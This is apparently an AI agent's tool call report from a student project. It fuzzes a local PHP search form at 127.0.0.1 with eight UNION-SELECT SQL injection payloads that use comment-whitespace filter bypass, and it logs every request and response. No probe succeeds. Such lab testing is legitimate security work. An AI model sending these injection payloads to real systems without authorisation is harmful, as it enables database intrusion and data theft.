# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3MsHPxU2pUM5vt2uWqt4zDS3HFh
- **Identifier**: search_dump_probe

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 4
delay-seconds: 0
form:
    username: '{{params(p)}}'
fuzztag: true
https: auto
max-body-size: 4096
max-requests: 8
method: POST
query: {}
redirect-times: 3
runtime_id: bc64f571-ca6c-47a2-9742-963918c6c74e
timeout: 10
url: http://127.0.0.1:8080/search.php
variables:
    p:
        - admin'/**/union/**/select/**/1,2,3,4,5,6,7,8
        - admin'/**/union/**/select/**/1,2,3,4,5,6,7,8,9
        - admin'/**/union/**/select/**/1,2,3,4,5,6,7,8,9,10
        - admin
        - admin'/**/union/**/select/**/1,2,3,4,5,6,7,8,9,10,11,12
        - admin'/**/union/**/select/**/1,2,3,4,5,6,7,8,9,10,11,12,13,14,15
        - x'/**/union/**/select/**/1,2,3,4,5,6,7,8
        - x'/**/union/**/select/**/1,2,3,4,5,6,7,8,9,10
``````````

## Execution Result Preview

``````````
RESULT:
{
  "filtered_count": 0,
  "items": [
    {
      "artifact_error": null,
      "body_size": 372,
      "duration_ms": 13,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 1,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/search.php",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /search.php HTTP/1.1\r\nHost: 127.0.0.1:8080\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 93\r\n\r\nusername=admin%27%2F%2A%2A%2Funion%2F%2A%2A%2Fselect%2F%2A%2A%2F1%2C2%2C3%2C4%2C5%2C6%2C7%2C8",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 342,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Tue, 01 Dec 2026 13:38:57 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 372\r\n\r\nYou are connected successfully!\u003cbr/\u003e No results\n\u003c!-- The search form --\u003e \n\u003cform action=\"search.php\" method=\"POST\"\u003e\n\u003cdiv class=\"form-group\"\u003e\n  \u003clabel for=\"user\"\u003eUsername:\u003c/label\u003e\n  \u003cinput type=\"text\" class=\"form-control\" id=\"username\" name=\"username\"\u003e\n\u003c/div\u003e\n\u003cbutton type=\"submit\" class=\"btn btn-default\"\u003eValidate\u003c/button\u003e\n\u003c/form\u003e\n\u003ca href=\"/index.php\"\u003eBack to index\u003c/a\u003e\u003cbr\u003e",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-713867724.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Tue, 01 Dec 2026 13:38:57 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 372\r\n\r\nYou are connected successfully!\u003cbr/\u003e No results\n\u003c!-- The search form --\u003e \n\u003cform action=\"search.php\" method=\"POST\"\u003e\n\u003cdiv class=\"form-group\"\u003e\n  \u003clabel for=\"user\"\u003eUsername:\u003c/label\u003e\n  \u003cinput type=\"text\" class=\"form-control\" id=\"username\" name=\"username\"\u003e\n\u003c/div\u003e\n\u003cbutton type=\"submit\" class=\"btn btn-default\"\u003eValidate\u003c/button\u003e\n\u003c/form\u003e\n\u003ca href=\"/index.php\"\u003eBack to index\u003c/a\u003e\u003cbr\u003e",
      "response_received": true,
      "response_size": 570,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:8080/search.php"
    },
    {
      "artifact_error": null,
      "body_size": 372,
      "duration_ms": 18,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 2,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/search.php",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /search.php HTTP/1.1\r\nHost: 127.0.0.1:8080\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 97\r\n\r\nusername=admin%27%2F%2A%2A%2Funion%2F%2A%2A%2Fselect%2F%2A%2A%2F1%2C2%2C3%2C4%2C5%2C6%2C7%2C8%2C9",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 346,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Tue, 01 Dec 2026 13:38:57 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 372\r\n\r\nYou are connected successfully!\u003cbr/\u003e No results\n\u003c!-- The search form --\u003e \n\u003cform action=\"search.php\" method=\"POST\"\u003e\n\u003cdiv class=\"form-group\"\u003e\n  \u003clabel for=\"user\"\u003eUsername:\u003c/label\u003e\n  \u003cinput type=\"text\" class=\"form-control\" id=\"username\" name=\"username\"\u003e\n\u003c/div\u003e\n\u003cbutton type=\"submit\" class=\"btn btn-default\"\u003eValidate\u003c/button\u003e\n\u003c/form\u003e\n\u003ca href=\"/index.php\"\u003eBack to index\u003c/a\u003e\u003cbr\u003e",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1382419292.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Tue, 01 Dec 2026 13:38:57 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 372\r\n\r\nYou are connected successfully!\u003cbr/\u003e No results\n\u003c!-- The search form --\u003e \n\u003cform action=\"search.php\" method=\"POST\"\u003e\n\u003cdiv class=\"form-group\"\u003e\n  \u003clabel for=\"user\"\u003eUsername:\u003c/label\u003e\n  \u003cinput type=\"text\" class=\"form-control\" id=\"username\" name=\"username\"\u003e\n\u003c/div\u003e\n\u003cbutton type=\"submit\" class=\"btn btn-default\"\u003eValidate\u003c/button\u003e\n\u003c/form\u003e\n\u003ca href=\"/index.php\"\u003eBack to index\u003c/a\u003e\u003cbr\u003e",
      "response_received": true,
      "response_size": 570,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:8080/search.php"
    },
    {
      "artifact_error": null,
      "body_size": 372,
      "duration_ms": 20,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 3,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/search.php",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /search.php HTTP/1.1\r\nHost: 127.0.0.1:8080\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 102\r\n\r\nusername=admin%27%2F%2A%2A%2Funion%2F%2A%2A%2Fselect%2F%2A%2A%2F1%2C2%2C3%2C4%2C5%2C6%2C7%2C8%2C9%2C10",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 352,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Tue, 01 Dec 2026 13:38:57 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 372\r\n\r\nYou are connected successfully!\u003cbr/\u003e No results\n\u003c!-- The search form --\u003e \n\u003cform action=\"search.php\" method=\"POST\"\u003e\n\u003cdiv class=\"form-group\"\u003e\n  \u003clabel for=\"user\"\u003eUsername:\u003c/label\u003e\n  \u003cinput type=\"text\" class=\"form-control\" id=\"username\" name=\"username\"\u003e\n\u003c/div\u003e\n\u003cbutton type=\"submit\" class=\"btn btn-default\"\u003eValidate\u003c/button\u003e\n\u003c/form\u003e\n\u003ca href=\"/index.php\"\u003eBack to index\u003c/a\u003e\u003cbr\u003e",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1986736912.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Tue, 01 Dec 2026 13:38:57 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 372\r\n\r\nYou are connected successfully!\u003cbr/\u003e No results\n\u003c!-- The search form --\u003e \n\u003cform action=\"search.php\" method=\"POST\"\u003e\n\u003cdiv class=\"form-group\"\u003e\n  \u003clabel for=\"user\"\u003eUsername:\u003c/label\u003e\n  \u003cinput type=\"text\" class=\"form-control\" id=\"username\" name=\"username\"\u003e\n\u003c/div\u003e\n\u003cbutton type=\"submit\" class=\"btn btn-default\"\u003eValidate\u003c/button\u003e\n\u003c/form\u003e\n\u003ca href=\"/index.php\"\u003eBack to index\u003c/a\u003e\u003cbr\u003e",
      "response_received": true,
      "response_size": 570,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:8080/search.php"
    },
    {
      "artifact_error": null,
      "body_size": 385,
      "duration_ms": 15,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 4,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/search.php",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /search.php HTTP/1.1\r\nHost: 127.0.0.1:8080\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 14\r\n\r\nusername=admin",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 263,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Tue, 01 Dec 2026 13:38:57 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 385\r\n\r\nYou are connected successfully!\u003cbr/\u003e User exists: admin\u003cbr/\u003e\n\u003c!-- The search form --\u003e \n\u003cform action=\"search.php\" method=\"POST\"\u003e\n\u003cdiv class=\"form-group\"\u003e\n  \u003clabel for=\"user\"\u003eUsername:\u003c/label\u003e\n  \u003cinput type=\"text\" class=\"form-control\" id=\"username\" name=\"username\"\u003e\n\u003c/div\u003e\n\u003cbutton type=\"submit\" class=\"btn btn-default\"\u003eValidate\u003c/button\u003e\n\u003c/form\u003e\n\u003ca href=\"/index.php\"\u003eBack to index\u003c/a\u003e\u003cbr\u003e",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1071803653.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Tue, 01 Dec 2026 13:38:57 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 385\r\n\r\nYou are connected successfully!\u003cbr/\u003e User exists: admin\u003cbr/\u003e\n\u003c!-- The search form --\u003e \n\u003cform action=\"search.php\" method=\"POST\"\u003e\n\u003cdiv class=\"form-group\"\u003e\n  \u003clabel for=\"user\"\u003eUsername:\u003c/label\u003e\n  \u003cinput type=\"text\" class=\"form-control\" id=\"username\" name=\"username\"\u003e\n\u003c/div\u003e\n\u003cbutton type=\"submit\" class=\"btn btn-default\"\u003eValidate\u003c/button\u003e\n\u003c/form\u003e\n\u003ca href=\"/index.php\"\u003eBack to index\u003c/a\u003e\u003cbr\u003e",
      "response_received": true,
      "response_size": 583,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:8080/search.php"
    },
    {
      "artifact_error": null,
      "body_size": 372,
      "duration_ms": 8,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 5,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/search.php",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /search.php HTTP/1.1\r\nHost: 127.0.0.1:8080\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 112\r\n\r\nusername=admin%27%2F%2A%2A%2Funion%2F%2A%2A%2Fselect%2F%2A%2A%2F1%2C2%2C3%2C4%2C5%2C6%2C7%2C8%2C9%2C10%2C11%2C12",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 362,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Tue, 01 Dec 2026 13:38:57 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 372\r\n\r\nYou are connected successfully!\u003cbr/\u003e No results\n\u003c!-- The search form --\u003e \n\u003cform action=\"search.php\" method=\"POST\"\u003e\n\u003cdiv class=\"form-group\"\u003e\n  \u003clabel for=\"user\"\u003eUsername:\u003c/label\u003e\n  \u003cinput type=\"text\" class=\"form-control\" id=\"username\" name=\"username\"\u003e\n\u003c/div\u003e\n\u003cbutton type=\"submit\" class=\"btn btn-default\"\u003eValidate\u003c/button\u003e\n\u003c/form\u003e\n\u003ca href=\"/index.php\"\u003eBack to index\u003c/a\u003e\u003cbr\u003e",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1841729267.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Tue, 01 Dec 2026 13:38:57 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 372\r\n\r\nYou are connected successfully!\u003cbr/\u003e No results\n\u003c!-- The search form --\u003e \n\u003cform action=\"search.php\" method=\"POST\"\u003e\n\u003cdiv class=\"form-group\"\u003e\n  \u003clabel for=\"user\"\u003eUsername:\u003c/label\u003e\n  \u003cinput type=\"text\" class=\"form-control\" id=\"username\" name=\"username\"\u003e\n\u003c/div\u003e\n\u003cbutton type=\"submit\" class=\"btn btn-default\"\u003eValidate\u003c/button\u003e\n\u003c/form\u003e\n\u003ca href=\"/index.php\"\u003eBack to index\u003c/a\u003e\u003cbr\u003e",
      "response_received": true,
      "response_size": 570,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:8080/search.php"
    },
    {
      "artifact_error": null,
      "body_size": 372,
      "duration_ms": 6,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 6,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/search.php",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /search.php HTTP/1.1\r\nHost: 127.0.0.1:8080\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 127\r\n\r\nusername=admin%27%2F%2A%2A%2Funion%2F%2A%2A%2Fselect%2F%2A%2A%2F1%2C2%2C3%2C4%2C5%2C6%2C7%2C8%2C9%2C10%2C11%2C12%2C13%2C14%2C15",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 377,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Tue, 01 Dec 2026 13:38:57 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 372\r\n\r\nYou are connected successfully!\u003cbr/\u003e No results\n\u003c!-- The search form --\u003e \n\u003cform action=\"search.php\" method=\"POST\"\u003e\n\u003cdiv class=\"form-group\"\u003e\n  \u003clabel for=\"user\"\u003eUsername:\u003c/label\u003e\n  \u003cinput type=\"text\" class=\"form-control\" id=\"username\" name=\"username\"\u003e\n\u003c/div\u003e\n\u003cbutton type=\"submit\" class=\"btn btn-default\"\u003eValidate\u003c/button\u003e\n\u003c/form\u003e\n\u003ca href=\"/index.php\"\u003eBack to index\u003c/a\u003e\u003cbr\u003e",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1934424728.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Tue, 01 Dec 2026 13:38:57 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 372\r\n\r\nYou are connected successfully!\u003cbr/\u003e No results\n\u003c!-- The search form --\u003e \n\u003cform action=\"search.php\" method=\"POST\"\u003e\n\u003cdiv class=\"form-group\"\u003e\n  \u003clabel for=\"user\"\u003eUsername:\u003c/label\u003e\n  \u003cinput type=\"text\" class=\"form-control\" id=\"username\" name=\"username\"\u003e\n\u003c/div\u003e\n\u003cbutton type=\"submit\" class=\"btn btn-default\"\u003eValidate\u003c/button\u003e\n\u003c/form\u003e\n\u003ca href=\"/index.php\"\u003eBack to index\u003c/a\u003e\u003cbr\u003e",
      "response_received": true,
      "response_size": 570,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:8080/search.php"
    },
    {
      "artifact_error": null,
      "body_size": 372,
      "duration_ms": 7,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 7,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/search.php",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /search.php HTTP/1.1\r\nHost: 127.0.0.1:8080\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 89\r\n\r\nusername=x%27%2F%2A%2A%2Funion%2F%2A%2A%2Fselect%2F%2A%2A%2F1%2C2%2C3%2C4%2C5%2C6%2C7%2C8",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 338,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Tue, 01 Dec 2026 13:38:57 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 372\r\n\r\nYou are connected successfully!\u003cbr/\u003e No results\n\u003c!-- The search form --\u003e \n\u003cform action=\"search.php\" method=\"POST\"\u003e\n\u003cdiv class=\"form-group\"\u003e\n  \u003clabel for=\"user\"\u003eUsername:\u003c/label\u003e\n  \u003cinput type=\"text\" class=\"form-control\" id=\"username\" name=\"username\"\u003e\n\u003c/div\u003e\n\u003cbutton type=\"submit\" class=\"btn btn-default\"\u003eValidate\u003c/button\u003e\n\u003c/form\u003e\n\u003ca href=\"/index.php\"\u003eBack to index\u003c/a\u003e\u003cbr\u003e",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2022901705.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Tue, 01 Dec 2026 13:38:57 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 372\r\n\r\nYou are connected successfully!\u003cbr/\u003e No results\n\u003c!-- The search form --\u003e \n\u003cform action=\"search.php\" method=\"POST\"\u003e\n\u003cdiv class=\"form-group\"\u003e\n  \u003clabel for=\"user\"\u003eUsername:\u003c/label\u003e\n  \u003cinput type=\"text\" class=\"form-control\" id=\"username\" name=\"username\"\u003e\n\u003c/div\u003e\n\u003cbutton type=\"submit\" class=\"btn btn-default\"\u003eValidate\u003c/button\u003e\n\u003c/form\u003e\n\u003ca href=\"/index.php\"\u003eBack to index\u003c/a\u003e\u003cbr\u003e",
      "response_received": true,
      "response_size": 570,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:8080/search.php"
    },
    {
      "artifact_error": null,
      "body_size": 372,
      "duration_ms": 4,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 8,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/search.php",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /search.php HTTP/1.1\r\nHost: 127.0.0.1:8080\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 98\r\n\r\nusername=x%27%2F%2A%2A%2Funion%2F%2A%2A%2Fselect%2F%2A%2A%2F1%2C2%2C3%2C4%2C5%2C6%2C7%2C8%2C9%2C10",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 347,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Tue, 01 Dec 2026 13:38:57 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 372\r\n\r\nYou are connected successfully!\u003cbr/\u003e No results\n\u003c!-- The search form --\u003e \n\u003cform action=\"search.php\" method=\"POST\"\u003e\n\u003cdiv class=\"form-group\"\u003e\n  \u003clabel for=\"user\"\u003eUsername:\u003c/label\u003e\n  \u003cinput type=\"text\" class=\"form-control\" id=\"username\" name=\"username\"\u003e\n\u003c/div\u003e\n\u003cbutton type=\"submit\" class=\"btn btn-default\"\u003eValidate\u003c/button\u003e\n\u003c/form\u003e\n\u003ca href=\"/index.php\"\u003eBack to index\u003c/a\u003e\u003cbr\u003e",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3351286055.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Tue, 01 Dec 2026 13:38:57 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 372\r\n\r\nYou are connected successfully!\u003cbr/\u003e No results\n\u003c!-- The search form --\u003e \n\u003cform action=\"search.php\" method=\"POST\"\u003e\n\u003cdiv class=\"form-group\"\u003e\n  \u003clabel for=\"user\"\u003eUsername:\u003c/label\u003e\n  \u003cinput type=\"text\" class=\"form-control\" id=\"username\" name=\"username\"\u003e\n\u003c/div\u003e\n\u003cbutton type=\"submit\" class=\"btn btn-default\"\u003eValidate\u003c/button\u003e\n\u003c/form\u003e\n\u003ca href=\"/index.php\"\u003eBack to index\u003c/a\u003e\u003cbr\u003e",
      "response_received": true,
      "response_size": 570,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:8080/search.php"
    }
  ],
  "mode": "multi",
  "output_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-2073729694.txt",
  "request_completed_count": 8,
  "request_count": 8,
  "request_sent_count": 8,
  "response_received_count": 8,
  "status_code_distribution": {
    "200": 8
  },
  "transport_error_count": 0
}

OBSERVATIONS:
[info] === HTTP FuzzTag multi-packet test: 8 requests, concurrent=4 ===
[info] [1/8] http://127.0.0.1:8080/search.php -> status=200, body=372 bytes, duration=13ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [4/8] http://127.0.0.1:8080/search.php -> status=200, body=385 bytes, duration=15ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [2/8] http://127.0.0.1:8080/search.php -> status=200, body=372 bytes, duration=18ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [3/8] http://127.0.0.1:8080/search.php -> status=200, body=372 bytes, duration=20ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [5/8] http://127.0.0.1:8080/search.php -> status=200, body=372 bytes, duration=8ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [6/8] http://127.0.0.1:8080/search.php -> status=200, body=372 bytes, duration=6ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [7/8] http://127.0.0.1:8080/search.php -> status=200, body=372 bytes, duration=7ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [8/8] http://127.0.0.1:8080/search.php -> status=200, body=372 bytes, duration=4ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] Results saved to: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-2073729694.txt
[info] === Batch Request Summary ===
Total: 8, Sent: 8, Responses: 8, Filtered: 0, Transport errors: 0
Status distribution: map[200:8]

--- Request #1 ---
URL: http://127.0.0.1:8080/search.php
Path: /search.php
HTTPS: false
Status: 200
Size: 372 bytes
Duration: 13ms
request #1 packet (preview):
POST /search.php HTTP/1.1
Host: 127.0.0.1:8080
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 93

username=admin%27%2F%2A%2A%2Funion%2F%2A%2A%2Fselect%2F%2A%2A%2F1%2C2%2C3%2C4%2C5%2C6%2C7%2C8
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-713867724.txt
Response:
HTTP/1.1 200 OK
Date: Tue, 01 Dec 2026 13:38:57 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 372

You are connected successfully!<br/> No results
<!-- The search form --> 
<form action="search.php" method="POST">
<div class="form-group">
  <label for="user">Username:</label>
  <input type="text" class="form-control" id="username" name="username">
</div>
<button type="submit" class="btn btn-default">Validate</button>
</form>
<a href="/index.php">Back to index</a><br>

--- Request #2 ---
URL: http://127.0.0.1:8080/search.php
Path: /search.php
HTTPS: false
Status: 200
Size: 372 bytes
Duration: 18ms
request #2 packet (preview):
POST /search.php HTTP/1.1
Host: 127.0.0.1:8080
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 97

username=admin%27%2F%2A%2A%2Funion%2F%2A%2A%2Fselect%2F%2A%2A%2F1%2C2%2C3%2C4%2C5%2C6%2C7%2C8%2C9
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1382419292.txt
Response:
HTTP/1.1 200 OK
Date: Tue, 01 Dec 2026 13:38:57 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 372

You are connected successfully!<br/> No results
<!-- The search form --> 
<form action="search.php" method="POST">
<div class="form-group">
  <label for="user">Username:</label>
  <input type="text" class="form-control" id="username" name="username">
</div>
<button type="submit" class="btn btn-default">Validate</button>
</form>
<a href="/index.php">Back to index</a><br>

--- Request #3 ---
URL: http://127.0.0.1:8080/search.php
Path: /search.php
HTTPS: false
Status: 200
Size: 372 bytes
Duration: 20ms
request #3 packet (preview):
POST /search.php HTTP/1.1
Host: 127.0.0.1:8080
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 102

username=admin%27%2F%2A%2A%2Funion%2F%2A%2A%2Fselect%2F%2A%2A%2F1%2C2%2C3%2C4%2C5%2C6%2C7%2C8%2C9%2C10
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1986736912.txt
Response:
HTTP/1.1 200 OK
Date: Tue, 01 Dec 2026 13:38:57 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 372

You are connected successfully!<br/> No results
<!-- The search form --> 
<form action="search.php" method="POST">
<div class="form-group">
  <label for="user">Username:</label>
